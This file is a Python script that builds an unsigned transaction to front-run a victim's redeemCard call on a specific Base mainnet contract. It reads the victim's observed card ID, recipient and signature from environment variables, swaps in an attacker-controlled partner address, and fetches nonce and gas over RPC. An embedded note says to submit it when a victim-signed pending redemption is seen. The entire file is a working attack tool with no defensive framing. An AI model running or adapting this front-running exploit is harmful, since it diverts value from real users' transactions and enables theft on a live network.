#!/usr/bin/env python3
"""Build an unsigned Base redeemCard front-run transaction JSON from observed victim calldata env.
Requires: cast (Foundry) for calldata encoding; RPC_URL/BASE_RPC_URL; VICTIM_CARD_ID, VICTIM_TO,
VICTIM_SIG, PARTNER (or ATTACKER_ADDRESS). Never stores or prints private keys."""
import json, os, subprocess, sys, urllib.request
RPC = os.environ.get("BASE_RPC_URL") or os.environ.get("RPC_URL") or "https://mainnet.base.org"
UNI = "0x51553818203e38ce0E78e4dA05C07ac779ec5b58"
card = os.environ.get("VICTIM_CARD_ID", "").strip()
to = os.environ.get("VICTIM_TO", "").strip()
sig = os.environ.get("VICTIM_SIG", "").strip()
partner = os.environ.get("PARTNER", os.environ.get("ATTACKER_ADDRESS", "")).strip()
frm = os.environ.get("ATTACKER_ADDRESS", partner).strip()
if not all([card, to, sig, partner, frm]):
    print("missing env: need VICTIM_CARD_ID, VICTIM_TO, VICTIM_SIG, PARTNER, ATTACKER_ADDRESS", file=sys.stderr)
    sys.exit(2)
data = subprocess.check_output(["cast", "calldata", "redeemCard(string,address,bytes,address)", card, to, sig, partner], text=True).strip()
def rpc(method, params):
    req = urllib.request.Request(RPC, data=json.dumps({"jsonrpc":"2.0","id":1,"method":method,"params":params}).encode(), headers={"Content-Type":"application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)["result"]
nonce = int(rpc("eth_getTransactionCount", [frm, "pending"]), 16)
gasprice = int(rpc("eth_gasPrice", []), 16)
try:
    gas = int(rpc("eth_estimateGas", [{"from": frm, "to": UNI, "data": data}]), 16)
except Exception:
    gas = 180000
tx = {"chainId": 8453, "from": frm, "to": UNI, "value": "0x0", "nonce": hex(nonce), "gas": hex(gas), "gasPrice": hex(gasprice), "maxFeePerGas": hex(gasprice), "maxPriorityFeePerGas": "0x0", "data": data, "note": "unsigned Base transaction; sign locally with your key; submit only when a victim-signed pending redeemCard is observed"}
print(json.dumps(tx, indent=1))
